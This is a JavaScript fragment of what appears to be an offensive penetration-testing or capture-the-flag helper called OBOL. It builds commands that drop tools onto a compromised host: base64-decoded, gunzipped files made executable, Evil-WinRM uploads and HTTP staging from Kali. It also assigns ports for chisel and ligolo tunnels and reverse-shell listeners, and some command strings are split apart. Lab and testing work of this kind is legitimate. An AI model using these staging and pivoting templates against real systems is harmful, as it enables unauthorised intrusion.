      if (sbVals.length && sbVals[sbVals.length - 1] && sbVals[sbVals.length - 1].b64) {
        stgB64Val = String(sbVals[sbVals.length - 1].b64);
      }
    }
    var inBandTarget = isWin
      ? ["$b64 = \"", stgB64Val, "\"; [IO.File]::WriteAll", "Bytes(\"", winInBandDst, "\", [Convert]::FromBase64", "String($b64))"].join("")
      : ["echo \"", stgB64Val, "\" | base64 -d | gunzip > ", dstPath, " && chmod +x ", dstPath].join("");
    var serverTag = "", serverVariant = "", serverCmd = "", serverNote = "";
    var targetTag = "", targetVariant = "", targetCmd = "", targetNote = "";
    if (inBand) {
      serverTag = "In-Band (Kali)";
      serverVariant = "encode " + fileName + " as base64 (zero network)";
      serverCmd = inBandKali;
      serverNote = "Zero-network transfer active: copy the base64 output from Kali and paste it into the target command below.";
      targetTag = "In-Band (Target)";
      targetVariant = "write " + dstPath + " inside session";
      targetCmd = inBandTarget;
      targetNote = "Runs purely inside your open shell session with zero outbound TCP sockets.";
    } else if (useWinrmUpload) {
      targetTag = "Stage via Evil-WinRM";
      if (isCwd && targetFileName.toLowerCase() === fileName.toLowerCase()) {
        targetVariant = "Evil-WinRM upload " + fileName + " (current directory)";
        targetCmd = ["up", "load ", srcPath].join("");
      } else {
        var quotedWinrmDst = "'" + (isCwd ? ("./" + targetFileName) : dstPath.replace(/\\/g, "/")) + "'";
        targetVariant = "Evil-WinRM upload " + fileName + " to " + quotedWinrmDst;
        targetCmd = ["up", "load ", srcPath, " ", quotedWinrmDst].join("");
      }
      targetNote = "Run inside your Evil-WinRM prompt. If NTLM sealing drops the session, OBOL will switch to HTTP staging automatically.";
    } else {
      serverTag = stPort.reusingActive ? "Verify HTTP" : "Serve HTTP";
      serverVariant = (stPort.reusingActive ? ("reusing Arsenal HTTP :" + portStr) : ("opens HTTP :" + portStr + " on Kali")) + " (" + wwwDir + ")";
      serverCmd = stPort.reusingActive ? verifyCmd : startCmd;
      serverNote = stPort.reusingActive
        ? (stPort.freshVerified ? ("Arsenal HTTP :" + portStr + " verified active recently. Expand to re-verify if restarted.") : ("Arsenal HTTP :" + portStr + " was recorded earlier (> 10m ago); run this check to confirm it is still up."))
        : ("Keep this HTTP server running in a separate Kali tab while transferring " + fileName + ".");
      targetTag = "Stage Tool";
      targetVariant = "fetch " + fileName + " -> " + dstPath;
      targetCmd = fetchCmd;
      targetNote = "Run inside your target shell before executing the command below.";
    }
    return {
      mode: inBand ? "inband" : (useWinrmUpload ? "winrm-upload" : "http"),
      preferInBand: inBand,
      lhost: lhost,
      pivotCallbackIp: pivCbIp || "",
      port: portStr,
      reusingActive: Boolean(stPort.reusingActive),
      freshVerified: Boolean(stPort.freshVerified),
      lastVerifiedAt: stPort.lastVerifiedAt,
      needsSudo: needsSudo,
      rotatedFrom: stPort.rotatedFrom,
      candidates: stPort.candidates,
      wwwDir: wwwDir,
      fileName: fileName,
      isCwd: isCwd,
      dstPath: dstPath,
      startCmd: startCmd,
      verifyCmd: verifyCmd,
      fetchCmd: fetchCmd,
      inBandKali: inBandKali,
      inBandTarget: inBandTarget,
      serverTag: serverTag,
      serverVariant: serverVariant,
      serverCmd: serverCmd,
      serverNote: serverNote,
      targetTag: targetTag,
      targetVariant: targetVariant,
      targetCmd: targetCmd,
      targetNote: targetNote
    };
  }
  OBOL.buildStagePlan = buildStagePlan;

  function lookupForwardedTarget(eng, localPort) {
    if (!eng || !eng.ports) return null;
    var p = ensure(eng);
    var lp = cleanPort(localPort);
    if (!lp || !p.forwards || !p.forwards[lp]) return null;
    return p.forwards[lp];
  }

  function resolvePortForwardLocalPort(eng, targetFacts, remotePort, opts) {
    opts = opts || {};
    var rp = cleanPort(remotePort) || '8080';
    var rpNum = parseInt(rp, 10) || 8080;
    var targetIp = String(opts.target || (eng && eng.activeTarget) || '').trim();
    var p = ensure(eng);
    var fwdKeys = Object.keys(p.forwards || {});
    for (var i = 0; i < fwdKeys.length; i++) {
      var fe = p.forwards[fwdKeys[i]];
      if (fe && fe.remotePort === rp && (!targetIp || !fe.target || fe.target === targetIp)) {
        return { port: fwdKeys[i], remotePort: rp, active: true };
      }
    }
    var chiselRelay = resolveTunnelPort(eng, 'chisel', targetFacts, targetIp);
    function isFreeLocal(candStr) {
      if (!candStr || candStr === chiselRelay) return false;
      var ent = p.entries[candStr];
      if (!ent) return true;
      return ent.status === 'free';
    }
    if (rpNum >= 1024 && isFreeLocal(rp)) {
      return { port: rp, remotePort: rp, active: false };
    }
    var shifted = rpNum + 10000 <= 65535 ? String(rpNum + 10000) : '';
    if (shifted && isFreeLocal(shifted)) {
      return { port: shifted, remotePort: rp, active: false };
    }
    var fallbacks = ['18080', '18443', '18000', '18888', '19000', '19443', '28080'];
    for (var j = 0; j < fallbacks.length; j++) {
      if (isFreeLocal(fallbacks[j])) return { port: fallbacks[j], remotePort: rp, active: false };
    }
    return { port: shifted || '18080', remotePort: rp, active: false };
  }

  OBOL.ports = {
    lookupForwardedTarget: lookupForwardedTarget,
    resolvePortForwardLocalPort: resolvePortForwardLocalPort,
    CALLBACK_POOL: CALLBACK_POOL,
    STAGING_POOL: STAGING_POOL,
    QUICK_PORTS: QUICK_PORTS,
    DEFAULT_LPORT: DEFAULT_LPORT,
    DEFAULT_HTTP_PORT: DEFAULT_HTTP_PORT,
    DEFAULT_SOCKS_PORT: DEFAULT_SOCKS_PORT,
    DEFAULT_LIGOLO_PORT: DEFAULT_LIGOLO_PORT,
    DEFAULT_CHISEL_PORT: DEFAULT_CHISEL_PORT,
    FRESH_ARSENAL_MS: FRESH_ARSENAL_MS,
    cleanPort: cleanPort,
    defaultPortsState: defaultPortsState,
    ensure: ensure,
    cacheKey: cacheKey,
    extractEgressInfo: extractEgressInfo,
    resolveLport: resolveLport,
    resolveStagingPort: resolveStagingPort,
    resolveTunnelPort: resolveTunnelPort,
    shouldPreferInBand: shouldPreferInBand,
    reservePort: reservePort,
    markFree: markFree,
    selectCardPort: selectCardPort,
    setPreferInBand: setPreferInBand,
    setTransferMode: setTransferMode,
    resolveTransferMode: resolveTransferMode,
    syncFromSsSnapshot: syncFromSsSnapshot,
    registerCommandHttpServer: registerCommandHttpServer,
    reconcileFromIngest: reconcileFromIngest,
    collectRootFlagTargets: collectRootFlagTargets,
    reclaimRootedListeners: reclaimRootedListeners,
    extractListenerPort: extractListenerPort,
    extractListenerTool: extractListenerTool,
    resolveTargetDisplay: resolveTargetDisplay,
    describePortOwner: describePortOwner,
    conflictDoctorDiagnosis: conflictDoctorDiagnosis,
    targetFirewallSummary: targetFirewallSummary,
    targetFirewallBadge: targetFirewallBadge,
    buildStagePlan: buildStagePlan
  };

  if (OBOL.store && typeof OBOL.store.active === 'function') {
    var activeEng = OBOL.store.active();
    if (activeEng) ensure(activeEng);
  }
})(typeof window !== 'undefined' ? window : globalThis);
